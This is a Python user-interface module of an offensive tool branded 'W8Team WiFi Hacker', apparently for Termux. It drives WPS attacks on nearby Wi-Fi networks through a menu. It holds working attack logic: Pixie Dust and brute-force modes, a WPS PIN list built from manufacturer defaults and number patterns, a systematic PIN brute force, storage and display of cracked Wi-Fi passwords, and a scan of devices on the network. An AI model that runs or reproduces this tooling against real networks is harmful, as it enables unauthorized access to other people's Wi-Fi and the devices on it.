# -*- coding: utf-8 -*-
"""
This module contains the user interface components.
"""

import sys
import os
import time
import subprocess
import shutil
import hashlib
import json
from datetime import datetime

try:
    import psutil
except ImportError:
    psutil = None

from .attacker import AutoAttacker, Companion
from .scanner import WiFiScanner
from .wps import WPSpin


class EnhancedReporter:
    """Enhanced reporting system for better output and analytics"""
    def __init__(self, reports_dir):
        self.reports_dir = reports_dir
        self.session_data = {
            'session_id': hashlib.md5(str(time.time()).encode()).hexdigest()[:8],
            'start_time': datetime.now().isoformat(),
            'targets': [],
            'attempts': [],
            'successes': [],
            'system_info': self._get_system_info()
        }

    def _get_system_info(self):
        """Collect system information for reporting"""
        info = {
            'python_version': sys.version,
            'platform': sys.platform,
            'timestamp': datetime.now().isoformat()
        }
        if psutil:
            info['cpu_count'] = psutil.cpu_count()
            info['memory'] = psutil.virtual_memory().total
        return info

    def log_attempt(self, bssid, pin, success=False, method='', time_taken=0):
        """Log each attack attempt"""
        attempt = {
            'timestamp': datetime.now().isoformat(),
            'bssid': bssid,
            'pin': pin,
            'success': success,
            'method': method,
            'time_taken': time_taken
        }
        self.session_data['attempts'].append(attempt)
        if success:
            self.session_data['successes'].append(attempt)

    def generate_html_report(self):
        """Generate a professional HTML report"""
        html_template = '''
<!DOCTYPE html>
<html>
<head>
    <title>W8Team WiFi Penetration Test Report</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 20px; background: #f5f5f5; }
        .container { max-width: 1200px; margin: 0 auto; background: white; padding: 20px; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
        .header { background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 20px; border-radius: 8px; margin-bottom: 20px; }
        .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 20px; margin: 20px 0; }
        .stat-card { background: #f8f9fa; padding: 15px; border-radius: 8px; text-align: center; border-left: 4px solid #667eea; }
        .stat-number { font-size: 2em; font-weight: bold; color: #667eea; }
        .stat-label { color: #666; margin-top: 5px; }
        table { width: 100%; border-collapse: collapse; margin: 20px 0; }
        th, td { padding: 12px; text-align: left; border-bottom: 1px solid #ddd; }
        th { background-color: #f8f9fa; }
        .success { color: #28a745; font-weight: bold; }
        .failed { color: #dc3545; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🛡️ W8Team WiFi Penetration Test Report</h1>
            <p>Session ID: {session_id} | Generated: {timestamp}</p>
        </div>

        <div class="stats">
            <div class="stat-card">
                <div class="stat-number">{total_attempts}</div>
                <div class="stat-label">Total Attempts</div>
            </div>
            <div class="stat-card">
                <div class="stat-number">{success_count}</div>
                <div class="stat-label">Successful Attacks</div>
            </div>
            <div class="stat-card">
                <div class="stat-number">{success_rate:.1f}%</div>
                <div class="stat-label">Success Rate</div>
            </div>
            <div class="stat-card">
                <div class="stat-number">{avg_time:.1f}s</div>
                <div class="stat-label">Avg Time/Attempt</div>
            </div>
        </div>

        <h2>📊 Attack Results</h2>
        <table>
            <tr>
                <th>Timestamp</th>
                <th>Target BSSID</th>
                <th>PIN</th>
                <th>Method</th>
                <th>Status</th>
                <th>Time (s)</th>
            </tr>
            {attempts_rows}
        </table>

        <h2>✅ Successful Attacks</h2>
        <table>
            <tr>
                <th>BSSID</th>
                <th>PIN Found</th>
                <th>Method Used</th>
                <th>Time Taken</th>
            </tr>
            {success_rows}
        </table>

        <div style="margin-top: 40px; padding: 20px; background: #f8f9fa; border-radius: 8px;">
            <h3>🔧 System Information</h3>
            <p><strong>Python Version:</strong> {python_version}</p>
            <p><strong>Platform:</strong> {platform}</p>
            <p><strong>Session Duration:</strong> {session_duration}</p>
        </div>
    </div>
</body>
</html>
        '''

        # Calculate statistics
        total_attempts = len(self.session_data['attempts'])
        success_count = len(self.session_data['successes'])
        success_rate = (success_count / max(total_attempts, 1)) * 100
        avg_time = sum(a.get('time_taken', 0) for a in self.session_data['attempts']) / max(total_attempts, 1)

        # Generate attempt rows
        attempts_rows = ''
        for attempt in self.session_data['attempts'][-50:]:  # Last 50 attempts
            status_class = 'success' if attempt['success'] else 'failed'
            status_text = '✅ SUCCESS' if attempt['success'] else '❌ FAILED'
            attempts_rows += f'''
            <tr>
                <td>{attempt['timestamp'][:19]}</td>
                <td>{attempt['bssid']}</td>
                <td>{attempt['pin']}</td>
                <td>{attempt['method']}</td>
                <td class="{status_class}">{status_text}</td>
                <td>{attempt['time_taken']:.1f}</td>
            </tr>
            '''

        # Generate success rows
        success_rows = ''
        for success in self.session_data['successes']:
            success_rows += f'''
            <tr>
                <td>{success['bssid']}</td>
                <td>{success['pin']}</td>
                <td>{success['method']}</td>
                <td>{success['time_taken']:.1f}s</td>
            </tr>
            '''

        # Calculate session duration
        start_time = datetime.fromisoformat(self.session_data['start_time'])
        session_duration = str(datetime.now() - start_time).split('.')[0]

        # Format the HTML
        html_content = html_template.format(
            session_id=self.session_data['session_id'],
            timestamp=datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
            total_attempts=total_attempts,
            success_count=success_count,
            success_rate=success_rate,
            avg_time=avg_time,
            attempts_rows=attempts_rows,
            success_rows=success_rows,
            python_version=self.session_data['system_info']['python_version'].split()[0],
            platform=self.session_data['system_info']['platform'],
            session_duration=session_duration
        )

        # Save HTML report
        if not os.path.exists(self.reports_dir):
            os.makedirs(self.reports_dir)

        filename = f"{self.reports_dir}/report_{self.session_data['session_id']}.html"
        with open(filename, 'w', encoding='utf-8') as f:
            f.write(html_content)

        return filename

    def save_json_report(self):
        """Export session data as JSON"""
        if not os.path.exists(self.reports_dir):
            os.makedirs(self.reports_dir)

        filename = f"{self.reports_dir}/session_{self.session_data['session_id']}.json"
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(self.session_data, f, indent=4)

        return filename


class MenuHandler:
    """Interactive menu system"""
    def __init__(self):
        self.interface = self._get_wifi_interface()
        self.auto_attacker = AutoAttacker(self.interface)

    def _get_wifi_interface(self):
        """Automatically detect WiFi interface for Termux"""
        try:
            # Common Termux WiFi interfaces
            possible_interfaces = ["wlan0", "wlo1", "wlp2s0", "wlx", "wifi0"]

            result = subprocess.run("ip link show", shell=True, capture_output=True, text=True, check=False)
            output = result.stdout

            for interface in possible_interfaces:
                if interface in output:
                    return interface

            # Fallback to wlan0
            return "wlan0"
        except Exception:
            return "wlan0"

    def show_wifi_networks(self, attack_mode="pixie", pin=None):
        """Show available networks and let user select"""
        try:
            with open('vulnwsc.txt', 'r', encoding='utf-8') as file:
                vuln_list = file.read().splitlines()
        except FileNotFoundError:
            vuln_list = []

        scanner = WiFiScanner(self.interface, vuln_list, reverse_scan=False)
        networks = scanner.iw_scanner()

        if not networks:
            print("[-] No WPS networks found")
            return None

        while True:
            try:
                choice = input("\n[?] Select network number (or 'r' to rescan): ").strip()
                if choice.lower() == 'r':
                    return self.show_wifi_networks(attack_mode)

                network_num = int(choice)
                if network_num in networks:
                    selected_network = networks[network_num]
                    return self._attack_selected_network(selected_network, attack_mode, pin)
                else:
                    print("[-] Invalid selection")
            except ValueError:
                print("[-] Please enter a valid number")
            except KeyboardInterrupt:
                return None

    def _attack_selected_network(self, network, attack_mode, pin=None):
        """Attack the selected network"""
        bssid = network['BSSID']
        essid = network['ESSID']

        print(f"\n[*] 🎯 Attacking: {essid} ({bssid})")
        print(f"[*] Method: {attack_mode}")

        companion = Companion(self.interface, save_result=True)

        start_time = time.time()
        success = False

        if attack_mode == "pixie":
            success = companion.single_connection(bssid, pixiemode=True)
        elif attack_mode == "bruteforce":
            success = companion.smart_bruteforce(bssid)
        elif attack_mode == "ai_pin":
            success = self._ai_pin_attack(companion, bssid)
        elif attack_mode == "custom_pin":
            success = companion.single_connection(bssid, pin=pin)
        else:
            success = False

        elapsed_time = time.time() - start_time

        if success:
            print(f"[+] ✅ Attack successful in {elapsed_time:.1f} seconds!")
            self._save_attack_result(bssid, essid, attack_mode, True, elapsed_time)
        else:
            print(f"[-] ❌ Attack failed after {elapsed_time:.1f} seconds")
            self._save_attack_result(bssid, essid, attack_mode, False, elapsed_time)

        companion.cleanup()
        input("\n[+] Press Enter to continue...")

    def _ai_pin_attack(self, companion, bssid):
        """AI-enhanced PIN prediction attack with full range brute force"""
        print("[*] 🤖 Starting AI PIN Prediction...")
        print("[*] 🎯 Will try ALL WPS PINs from 00000000 to 99999999")
        print("[*] 📊 Total combinations: 100,000,000 PINs")

        # Phase 1: Try AI-generated high-probability PINs first
        print("[*] 🧠 Phase 1: Trying AI-generated high-probability PINs...")
        ai_pins = self._generate_ai_pins(bssid)

        for i, pin in enumerate(ai_pins[:100]):  # Try top 100 AI predictions first
            print(f"[*] 🎯 AI PIN {i+1}/100: {pin}")
            success = companion.single_connection(bssid, pin)

            if success:
                print(f"[+] ✅ AI PIN successful: {pin}")
                return True

        print("[*] 🔄 Phase 1 complete. Starting full range brute force...")

        # Phase 2: Smart brute force with intelligent patterns
        print("[*] 🚀 Phase 2: Smart Pattern-Based PIN Attack")
        print("[*] 🧠 Using intelligent attack order (most likely patterns first)")

        wps_gen = WPSpin()
        tried_pins = set(ai_pins)  # Don't repeat AI pins
        attempt_count = 0

        # Smart PIN generation strategies (ordered by likelihood)
        smart_patterns = [
            self._generate_common_pins(),
            self._generate_manufacturer_defaults(),
            self._generate_date_patterns(),
            self._generate_sequential_patterns(),
            self._generate_repetitive_patterns(),
            self._generate_keyboard_patterns(),
            self._generate_mathematical_patterns(bssid),
            self._generate_random_smart_pins(bssid)
        ]

        for pattern_name, pin_generator in smart_patterns:
            print(f"[*] 🎯 Trying {pattern_name} patterns...")

            for pin_base in pin_generator:
                if len(pin_base) == 7:
                    checksum = wps_gen.checksum(int(pin_base))
                    full_pin = pin_base + str(checksum)
                elif len(pin_base) == 8:
                    full_pin = pin_base
                else:
                    continue

                if full_pin in tried_pins:
                    continue

                tried_pins.add(full_pin)
                attempt_count += 1

                # Display progress every 1000 attempts
                if attempt_count % 1000 == 0:
                    print(f"[*] 📈 Smart Attack Progress: {attempt_count:,} PINs tested | Current: {full_pin}")

                # Try the PIN
                success = companion.single_connection(bssid, full_pin)

                if success:
                    print(f"[+] ✅ SMART PIN FOUND: {full_pin}")
                    print(f"[+] 🧠 Found using {pattern_name} strategy!")
                    print(f"[+] 🏆 Cracked after {attempt_count:,} smart attempts!")
                    return True

                # Save progress every 10,000 attempts
                if attempt_count % 10000 == 0:
                    self._save_bruteforce_progress(bssid, attempt_count, full_pin)

        print(f"[-] 🤔 Smart patterns exhausted after {attempt_count:,} attempts")
        print("[*] 🔄 Falling back to systematic brute force (if enabled)...")

        # Phase 3: Systematic brute force (optional - can be disabled for speed)
        return self._systematic_bruteforce(companion, bssid, tried_pins, attempt_count)

    def _generate_ai_pins(self, bssid):
        """Generate AI-predicted PINs based on BSSID patterns"""
        pins = []

        # Extract MAC address parts
        mac_parts = bssid.replace(':', '').upper()

        # Pattern-based PIN generation
        # Last 6 digits patterns
        last6 = mac_parts[-6:]
        pins.append(last6 + "00")
        pins.append(last6 + "01")
        pins.append(last6 + "11")

        # Common manufacturer patterns
        oui = mac_parts[:6]  # Organizational Unique Identifier

        # Add common PIN patterns for different manufacturers
        manufacturer_pins = {
            "001F3F": ["12345670", "00000000", "11111111"],  # Huawei
            "B0487A": ["20172527", "12345670"],              # Technicolor
            "00E04C": ["12345678", "87654321"],              # Realtek
            "D4BF7F": ["20852085", "12345670"],              # Upvel
        }

        if oui in manufacturer_pins:
            pins.extend(manufacturer_pins[oui])

        # Mathematical patterns based on MAC
        try:
            mac_int = int(mac_parts, 16)
            pins.append(str(mac_int % 100000000).zfill(8))
            pins.append(str((mac_int // 1000) % 100000000).zfill(8))
        except ValueError:
            pass

        # Date-based patterns (common router defaults)
        current_year = datetime.now().year
        for year in range(current_year, current_year - 5, -1):
            pins.append(f"{year}0101")
            pins.append(f"0101{year}")

        # Remove duplicates and ensure valid checksum
        unique_pins = []
        wps_gen = WPSpin()

        for pin in pins:
            if len(pin) == 8 and pin not in unique_pins:
                unique_pins.append(pin)
            elif len(pin) == 7:
                # Add checksum
                try:
                    pin_with_checksum = pin + str(wps_gen.checksum(int(pin)))
                    if pin_with_checksum not in unique_pins:
                        unique_pins.append(pin_with_checksum)
                except ValueError:
                    pass

        return unique_pins[:100]  # Return top 100 predictions

    def _generate_common_pins(self):
        """Generate most common WPS PINs found in the wild"""
        common_pins = [
            # Most common WPS PINs
            "1234567", "0000000", "1111111", "2222222", "3333333", "4444444",
            "5555555", "6666666", "7777777", "8888888", "9999999",
            "1234560", "0123456", "9876543", "1357913", "2468024",
            "1122334", "5566778", "9900112", "3344556", "7788990",
            "0101010", "1010101", "2020202", "3030303", "4040404",
            "5050505", "6060606", "7070707", "8080808", "9090909",
            # Default admin pins
            "1234567", "7654321", "0987654", "5432109", "9876543",
            "1111000", "2222000", "3333000", "4444000", "5555000",
            "6666000", "7777000", "8888000", "9999000", "0000111"
        ]
        return ("Common WPS PINs", common_pins)

    def _generate_manufacturer_defaults(self):
        """Generate manufacturer default PINs"""
        defaults = [
            # Router manufacturer defaults
            "1234567", "0000000", "1111111", "2017252", "4626484", "7622990",
            "6232714", "1086411", "3195719", "3043203", "7141225", "6817554",
            "9566146", "9571911", "4856371", "2085483", "4397768", "0529417",
            "9995604", "3561153", "6795814", "3425928", "9422988", "9575521",
            # Common ISP defaults
            "2017252", "2008001", "2010001", "2011001", "2012001", "2013001",
            "2014001", "2015001", "2016001", "2017001", "2018001", "2019001",
            "2020001", "2021001", "2022001", "2023001", "2024001"
        ]
        return ("Manufacturer Defaults", defaults)

    def _generate_date_patterns(self):
        """Generate date-based patterns"""
        date_pins = []
        current_year = datetime.now().year

        # Years (2000-2030)
        for year in range(2000, 2031):
            date_pins.extend([
                f"{year}010", f"{year}000", f"{year}123", f"{year}111",
                f"010{year}", f"123{year}", f"111{year}", f"000{year}",
                f"{str(year)[2:]}0101", f"{str(year)[2:]}1111", f"{str(year)[2:]}0000"
            ])

        # Months and days
        for month in range(1, 13):
            for day in range(1, 32):
                if month <= 12 and day <= 31:
                    date_pins.extend([
                        f"{month:02d}{day:02d}{current_year % 100:02d}",
                        f"{day:02d}{month:02d}{current_year % 100:02d}",
                        f"{current_year % 100:02d}{month:02d}{day:02d}"
                    ])

        return ("Date Patterns", date_pins[:10000])  # Limit for performance

    def _generate_sequential_patterns(self):
        """Generate sequential number patterns"""
        sequential = []

        # Ascending sequences
        for start in range(0, 6):
            seq = ""
            for i in range(7):
                seq += str((start + i) % 10)
            sequential.append(seq)

        # Descending sequences
        for start in range(9, 3, -1):
            seq = ""
            for i in range(7):
                seq += str((start - i) % 10)
            sequential.append(seq)

        # Step sequences
        for step in [2, 3, 4, 5]:
            for start in range(0, 10):
                seq = ""
                for i in range(7):
                    seq += str((start + i * step) % 10)
                sequential.append(seq)

        return ("Sequential Patterns", sequential)

    def _generate_repetitive_patterns(self):
        """Generate repetitive number patterns"""
        repetitive = []

        # Same digit repeated
        for digit in range(10):
            repetitive.append(str(digit) * 7)

        # Two digit patterns
        for d1 in range(10):
            for d2 in range(10):
                if d1 != d2:
                    pattern = (str(d1) + str(d2)) * 3 + str(d1)
                    repetitive.append(pattern)

        # Three digit patterns
        for d1 in range(10):
            for d2 in range(10):
                for d3 in range(10):
                    if len(set([d1, d2, d3])) == 3:
                        pattern = (str(d1) + str(d2) + str(d3)) * 2 + str(d1)
                        repetitive.append(pattern)
                        if len(repetitive) > 1000:  # Limit for performance
                            break
                if len(repetitive) > 1000:
                    break
            if len(repetitive) > 1000:
                break

        return ("Repetitive Patterns", repetitive)

    def _generate_keyboard_patterns(self):
        """Generate keyboard layout based patterns"""
        keyboard_patterns = [
            # QWERTY patterns (converted to numbers)
            "1234567", "7654321", "2468013", "1357924", "9630741",
            "1472583", "3692581", "7410852", "8520741", "9630147",
            # Phone keypad patterns
            "1593572", "3571593", "7539514", "1590123", "3570951",
            "7530159", "9510357", "2580147", "4680357", "6420159"
        ]
        return ("Keyboard Patterns", keyboard_patterns)

    def _generate_mathematical_patterns(self, bssid):
        """Generate mathematical sequence based patterns"""
        try:
            # mac_int = int(bssid.replace(':', ''), 16) # Unused in this function logic, but kept in original
            pass
        except ValueError:
            pass

        math_patterns = []

        # Fibonacci-like sequences
        for seed in range(1, 10):
            fib = [seed, seed]
            for _ in range(5):
                fib.append((fib[-1] + fib[-2]) % 10)
            math_patterns.append(''.join(map(str, fib)))

        # Prime number based
        primes = [2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47]
        for i in range(len(primes) - 6):
            pattern = ''.join(str(p % 10) for p in primes[i:i+7])
            math_patterns.append(pattern)

        # MAC address derived patterns
        mac_digits = ''.join(filter(str.isdigit, bssid.replace(':', '')))
        if len(mac_digits) >= 7:
            math_patterns.append(mac_digits[:7])
            math_patterns.append(mac_digits[-7:])
            math_patterns.append(mac_digits[:7][::-1])  # Reverse

        return ("Mathematical Patterns", math_patterns)

    def _generate_random_smart_pins(self, bssid):
        """Generate smart random PINs based on BSSID entropy"""
        smart_randoms = []

        # Use BSSID as seed for deterministic "random" generation
        for i in range(1000):
            seed = f"{bssid}{i}"
            hash_result = hashlib.md5(seed.encode()).hexdigest()
            numeric_hash = ''.join(filter(str.isdigit, hash_result))
            if len(numeric_hash) >= 7:
                smart_randoms.append(numeric_hash[:7])

        return ("Smart Random", smart_randoms)

    def _systematic_bruteforce(self, companion, bssid, tried_pins, start_count):
        """Systematic brute force as last resort (can be disabled)"""
        print("[*] ⚠️  Starting systematic brute force (this may take a very long time)")
        print("[*] 💡 Tip: You can stop this and try other targets instead")

        wps_gen = WPSpin()

        # Start from where smart patterns left off
        for base_num in range(start_count, 10000000):  # Only try up to 10M for practicality
            base_pin = f"{base_num:07d}"
            checksum = wps_gen.checksum(int(base_pin))
            full_pin = base_pin + str(checksum)

            if full_pin in tried_pins:
                continue

            if base_num % 50000 == 0:
                progress = (base_num / 10000000) * 100
                print(f"[*] 📈 Systematic Progress: {progress:.1f}% | PIN: {full_pin} | {base_num:,}/10,000,000")

            success = companion.single_connection(bssid, full_pin)

            if success:
                print(f"[+] ✅ SYSTEMATIC PIN FOUND: {full_pin}")
                print(f"[+] 🏆 Total attempts: {base_num + start_count:,}")
                return True

        print("[-] 🔚 Systematic brute force completed (10M attempts)")
        return False

    def _save_bruteforce_progress(self, bssid, current_pin, last_pin):
        """Save brute force progress for resuming later"""
        try:
            progress_data = {
                'bssid': bssid,
                'current_pin': current_pin,
                'last_pin_tried': last_pin,
                'timestamp': datetime.now().isoformat(),
                'progress_percent': (current_pin / 100000000) * 100
            }

            filename = f"bruteforce_progress_{bssid.replace(':', '')}.json"
            with open(filename, 'w', encoding='utf-8') as f:
                json.dump(progress_data, f, indent=2)

            print(f"[*] 💾 Progress saved: {current_pin:,}/100,000,000 ({progress_data['progress_percent']:.3f}%)")
        except Exception as e:
            print(f"[-] ⚠️ Could not save progress: {e}")

    def _save_attack_result(self, bssid, essid, method, success, time_taken):
        """Save attack results to file"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        status = "SUCCESS" if success else "FAILED"
        result_line = f"{timestamp} | {bssid} | {essid} | {method} | {status} | {time_taken:.1f}s\n"

        with open("attack_history.txt", "a", encoding="utf-8") as f:
            f.write(result_line)

    def view_saved_passwords(self):
        """Display all saved passwords"""
        print("\n╔══════════════════════════════════════════════════════════════╗")
        print("║                     💾 SAVED PASSWORDS                      ║")
        print("╚══════════════════════════════════════════════════════════════╝")

        files_to_check = [
            ("reports/stored.csv", "CSV Format"),
            ("reports/All WIFI Passoword And WPS Pin.txt", "Text Format"),
            ("attack_history.txt", "Attack History"),
            ("auto_attack_results.txt", "Auto Attack Results")
        ]

        found_any = False

        for filename, description in files_to_check:
            if os.path.exists(filename):
                found_any = True
                print(f"\n[+] {description}: {filename}")

                try:
                    with open(filename, 'r', encoding='utf-8') as f:
                        content = f.read()
                        if content.strip():
                            lines = content.strip().split('\n')
                            print(f"    📋 Total entries: {len(lines)}")

                            # Show last 5 entries
                            print("    🔍 Recent entries:")
                            for line in lines[-5:]:
                                print(f"    • {line}")
                        else:
                            print("    📝 File is empty")

                except Exception as e:
                    print(f"    ❌ Error reading file: {e}")
            else:
                print(f"[-] {description}: Not found")

        if not found_any:
            print("\n[-] No saved passwords found")
            print("[*] Attack some networks first to save passwords!")

        input("\n[+] Press Enter to continue...")

    def enter_pin_and_get_key(self):
        """Enter a PIN and get the key"""
        pin = input("\n[?] Enter the WPS PIN: ").strip()
        if not pin.isdigit() or len(pin) not in [4, 8]:
            print("[-] Invalid PIN. Please enter a 4 or 8-digit PIN.")
            return

        self.show_wifi_networks(attack_mode="custom_pin", pin=pin)

    def show_connected_devices(self):
        """Show devices connected to the network"""
        if not shutil.which("arp-scan"):
            print("[!] arp-scan is not installed. Please install it to use this feature.")
            if input("[?] Do you want to install it now? (y/n): ").lower() == 'y':
                try:
                    subprocess.run("pkg install -y arp-scan", shell=True, check=True)
                except (subprocess.CalledProcessError, FileNotFoundError):
                    print("[-] Failed to install arp-scan. Please install it manually.")
                    return
            else:
                return

        print("\n[*] Scanning for connected devices...")
        try:
            result = subprocess.run(f"arp-scan --localnet --interface={self.interface}",
                                    shell=True, capture_output=True, text=True, check=True)
            print(result.stdout)
        except (subprocess.CalledProcessError, FileNotFoundError) as e:
            print(f"[-] Error running arp-scan: {e}")
            print("[-] Make sure you are connected to a WiFi network.")

        input("\n[+] Press Enter to continue...")

    def run_menu(self):
        """Main menu loop"""
        while True:
            os.system('clear' if os.name == 'posix' else 'cls')
            show_w8team_banner()
            show_main_menu()

            try:
                choice = input("\n[?] Select option (1-7): ").strip()

                if choice == "1":
                    self.auto_attacker.auto_find_and_attack()
                    input("\n[+] Press Enter to continue...")

                elif choice == "2":
                    self.show_wifi_networks("pixie")

                elif choice == "3":
                    self.show_wifi_networks("bruteforce")

                elif choice == "4":
                    self.show_wifi_networks("ai_pin")

                elif choice == "5":
                    self.view_saved_passwords()

                elif choice == "6":
                    self.enter_pin_and_get_key()

                elif choice == "7":
                    self.show_connected_devices()

                elif choice == "8":
                    print("\n[*] 👋 Thanks for using W8Team WiFi Hacker!")
                    print("[*] 📱 Follow us: https://t.me/W8SOJIB")
                    break

                else:
                    print("[-] Invalid option. Please select 1-8")
                    time.sleep(1)

            except KeyboardInterrupt:
                print("\n\n[*] 👋 Goodbye!")
                break
            except Exception as e:
                print(f"[-] Error: {e}")
                time.sleep(2)


def show_w8team_banner():
    current_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    banner_text = f"""
╔═══════════════════ LIVE STATISTICS ═══════════════════╗
║ TIME: {current_time}                    ║
║ AUTHOR: W8Team/W8SOJIB                              ║
║ TELEGRAM: https://t.me/W8SOJIB                      ║
╚═══════════════════════════════════════════════════════╝
    """
    print(banner_text)


def show_main_menu():
    menu = """
╔══════════════════════════════════════════════════════════════╗
║                  🛡️  W8Team WiFi Hacker                     ║
║                    Advanced Auto System                      ║
║                     💚 This Tool Free 💚                     ║
╠══════════════════════════════════════════════════════════════╣
║  [1] 🚀 Auto Attack - Find High Vulnerability & Auto Hack    ║
║  [2] 📡 Scan & Attack WiFi - Select Target & Pixie Dust     ║
║  [3] 🔥 BruteForce Attack - Scan, Select & PIN Attack       ║
║  [4] 🤖 AI PIN Prediction - ALL 100 Million PINs Attack     ║
║  [5] 📋 View All Saved Passwords                            ║
║  [6] ✍️ Enter Pin and Get Key                               ║
║  [7] 📡 Show Connected Devices                              ║
║  [8] 🚪 Exit                                                ║
╚══════════════════════════════════════════════════════════════╝
    """
    print(menu)
